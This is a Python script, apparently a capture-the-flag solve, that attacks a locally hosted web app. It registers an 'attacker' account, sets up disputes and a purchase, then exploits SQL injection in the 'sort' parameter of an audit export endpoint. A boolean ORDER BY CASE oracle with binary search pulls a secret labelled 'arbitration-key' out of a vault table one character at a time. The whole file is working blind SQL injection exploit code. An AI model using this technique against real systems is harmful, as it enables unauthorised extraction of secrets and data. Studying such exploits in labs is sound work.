import uuid

import requests

BASE = 'http://127.0.0.1:61006'
SESSION = requests.Session()


def oracle(condition):
    sort = f'account_id" ASC, CASE WHEN ({condition}) THEN id ELSE -id END ASC --'
    r = SESSION.get(f'{BASE}/api/audit/export', params={'sort': sort})
    r.raise_for_status()
    rows = r.json()['rows']
    return rows[0]['id'] < rows[-1]['id']


handle = f'attacker-{uuid.uuid4().hex[:8]}'
r = SESSION.post(f'{BASE}/api/register', json={'handle': handle})
r.raise_for_status()

for merchant in ('northwind', 'acme-freight'):
    r = SESSION.post(
        f'{BASE}/api/disputes',
        json={'merchant': merchant, 'amount': 400},
    )
    r.raise_for_status()
    dispute = r.json()['dispute']

r = SESSION.post(f'{BASE}/api/listings/compliance-bond/buy')
r.raise_for_status()

secret = 'RECURSION{'
for position in range(len(secret) + 1, 128):
    low, high = 32, 126
    while low < high:
        middle = (low + high) // 2
        condition = (
            '(SELECT unicode(substr(secret,'
            f"{position},1)) FROM vault WHERE label='arbitration-key') > {middle}"
        )

        if oracle(condition):
            low = middle + 1
        else:
            high = middle

    secret += chr(low)
    print(secret)

    if secret.endswith('}'):
        break
